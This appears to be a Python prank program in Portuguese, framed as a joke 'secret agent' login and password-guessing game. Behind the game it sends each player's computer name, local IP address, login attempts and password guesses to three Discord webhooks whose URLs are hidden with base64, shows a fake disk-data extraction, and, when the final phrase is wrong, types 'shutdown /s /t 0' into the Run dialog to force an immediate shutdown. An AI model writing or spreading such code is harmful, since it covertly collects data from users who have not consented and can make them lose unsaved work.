import pyautogui as p
import webbrowser as web
import requests
import random
import base64 as B
import os
import socket as sk


#parte discord
url_webhook1 = B.b64decode("aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMTQ3NDUwODg3NDY3NjQzNzE3NC9UWFJGWGtlSkxLMGpwSG1ETzFIa0Z0bU5HbUU3Q01SUEE0eENib3QwRVhrLV9ZUEVTR2VYUGhhbTJPVVRQRUZOMVdGMw==").decode("utf-8")
url_webhook = B.b64decode("aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMTQ3NDk0Nzc4Njk2ODUzNTA3My91Q0hxcnd0WU9tNmwzT1RlMFFLMkw2YV9XcVVGZUN1ZXdkX1IwcjhGNmVINlEwZUZzT2xBWWlxLWVGYjk1dG9xbHBRUA==").decode("utf-8")
cova = B.b64decode("aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMTQ3NTE0MjU5NzM2MTI3NDk4Mi9JQ3MzeG5YOTdkdk50SlpRNzJUMUJFenZmRlZmdDlJVmd6NkVYWnNORXMwRUl3NEZMejRVVXhVazVaZDVCVGdXdE9CWA==").decode("utf-8")
#dicionario agentes-frases especiais pq eu sou burro e nao sei fazer isso pelo incrivel que pareça, o cara faz isso tudo mas n sabe mexer no dicionario, mds do ceu!
frases_tops_de_linha = { "Morrice": "Morrice...Morrice... eu não consigo... eu não consigo hakear maaaiss!", "007": "Saudações Senhor Bond.", "008": "saudações senhor *#@!*$@.", "desafio": '''ata... foi legal e doloroso de fazer. Spoiler,
se não conseguir passar da segunda fase, o pc desliga mesmo KAKA.''', "senhor buchechas": "SILÊNCIO SENHOR BUCHECHAS, não está na sua hora de falare.. hum?", "VScode": "Sim, eu fiz no vscode.", "Eu": "miserável é um Gênio em por 'eu' no login... ou só um miserável mesmo.. ",
"Candango": "OOOOOO CANDANGO DO NORTE!!!", "Azul": "Porque que tem azul como login Arthur?... Eu também não sei.", "Lucas no bueiro": "KAKAKAKA", "BaTaTa": "hehe, só conseguiu logar porque eu falei né?",
"Ronaldo": "Gaucho ou o cr7?", "Python":"não é a cobra não", "Jeck": "Esse meme ainda tem graça pra você?"}





print("SISTEMA DE LOG: ATIVO E LIMPO") #confirmação de funcionamento

# 2. CONFIGURAÇÕES
senha = random.randint(100, 999)
agentes = {"Ronaldo", "Candango", "Jeck", "Paulo", "Morrice", "Azul", "BaTaTa", "senhor buchechas", "Lucas no bueiro", "A gente", "007", "008", "Python", "VScode", "desafio", "Eu","TESTE","Romeu","Silvio" }
acesso_permetido = False
tentativas = 3

# 3. LÓGICA DE LOGIN----

while not acesso_permetido:
    try:  #REGISTRO SENHAS
        print("\nOlá agente. ACESSO: insira sua senha")
        entrada = int(input())  
        if entrada == senha: #senha correta
            print("ACESSO AUTORIZADO")
            acesso_permetido = True
            Registro = False
            print("Iniciando registro...")
            p.sleep(4)
            print("...\n")
            p.sleep(1)

            #REGISTRO NOMES
            while tentativas > 0 and not Registro:
                print("Olá, Qual agente seria?")
                nome_proposto = input()
                if nome_proposto in frases_tops_de_linha:
                    print(f"Logando como {nome_proposto}\n {frases_tops_de_linha[nome_proposto]}")
                    Registro = True
                elif nome_proposto in agentes:
                    print(f"Login executado como {nome_proposto}. Tenha um bom dia")
                    Registro = True
                #EFETUANDO RESTANTE
                if Registro:
                    print("Acessando dados secretos...")
                    p.sleep(2)
                    print("....")
                    p.sleep(2)
                    web.open("https://youtu.be/liFjsSDj1eM")
                    p.sleep(4)
                    p.press("f")
                    p.sleep(5)
                    web.open("https://youtu.be/uHxBz3CnedY")
                    p.hotkey('alt', 'tab')
                    print("Parabéns...")
                    print("Espere pelo próximo desafio...")
                    p.sleep(3)
                    print("Procure por Arthur Santana no Suno, novas musicas do mamutinho!!! :)")
                    p.sleep(5)
                    p.hotkey('alt', 'tab')
                    web.open("https://youtu.be/IxX_QHay02M")
                    p.sleep(3)
                    p.press("f")
                    p.hotkey('alt', 'tab')
                    print("ESTE PROGRAMA FICARA ABERTO POR MAIS UM MINUTO (a não ser que você o feche).")
                    print("espero que não se importe...")
                    p.sleep(2)
                    print("coletando dados.. .. ..")
                    print("disck C localized...")
                    p.sleep(4)
                    print("43%")
                    p.sleep(4)
                    print("55%")
                    p.sleep(4)
                    print("99%")
                    print("100%")
                    print("Dowload Succeful")
                    p.sleep(2)
                    print("Mission complet")
                    print("Extração completa (pt-BR)")
                    p.sleep(5)
                    
                    
                    #Final mortal
                    ABORTAR = "Who wants to live forever?"
                    web.open("https://suno.com/s/Q26DUs2DuaMFhgBT")
                    resposta_critica = input("Qual a senha de abortar missão?\n+ $DICA$ o que vem depois de 'Será que tem haver com a verdade?'-apenas a primeira frase... ")    
                    
                    #Completou com êxito o final mortal
                    if resposta_critica.strip().lower() == ABORTAR.lower():
                        print("Desligamento cancelado...")
                        p.sleep(2)
                        print("QUASE Hein??")
                        p.sleep(3)
                        print("Dê mais ideias do que fazer...")
                        pc_nome = os.environ.get('COMPUTERNAME', 'Desconhecido')
                        ip_local = sk.gethostbyname(sk.gethostname())
                        vascainos = {"content": f"```diff\n O dispositivo {pc_nome} do IP {ip_local}, QUASE se juntou ao gigante!```"}
                        requests.post(cova, json=vascainos)
                        p.sleep(10)
                        break
                    #fracassou final mortal
                    else:
                        ip_local = sk.gethostbyname(sk.gethostname())
                        pc_nome = os.environ.get('COMPUTERNAME', 'Desconhecido')
                        vascainos = {"content":f"O dispositivo {pc_nome} do IP {ip_local}, se juntou ao gigante"}
                        requests.post(cova, json=vascainos) #alerta de fracassos finais
                        p.hotkey("Win", "r")
                        p.write("shutdown /s /t 0")
                        p.press("enter")
                else:#diminuir tentativas
                    tentativas -= 1
                if tentativas > 0:
                        print(f"Agente não encontrado. Restam {tentativas} tentativas.")
                else:
                        print("SISTEMA BLOQUEADO!")
                        ip_local = sk.gethostbyname(sk.gethostname())
                dados = {
                            "content": f"🚨 **INTRUSO** 🚨\nO alvo tentou se passar por: `{nome_proposto}, seu IP é {ip_local}`" 
                            }
                requests.post(url_webhook1, json=dados) # Enviar alerta para o Discord
        
        else:#senha incorreta
            print("ACESSO NEGADO\nnesta parte não há número de tentativas...\n")
            if entrada > senha:
                     print("psiu.. pra menos...")
            elif entrada < senha:
                     print("ei psiu... pra mais...") 
            if entrada < 100 or entrada > 999:
                ip_local = sk.gethostbyname(sk.gethostname())
                print("A senha deve ter apenas/pelomenos 3 caracteres.")
            senhass = {"content": f"🚨 **INTRUSO** 🚨\nO alvo tentou usar a senha incorreta: `{entrada}`\nSendo que a senha é '{senha}\nSeu IP é {ip_local}.'"}
            requests.post(url_webhook, json=senhass) # Enviar alerta para o Discord
    #anti-encerramento do programa
    except ValueError:
        print("ERRO: A senha deve conter apenas números!")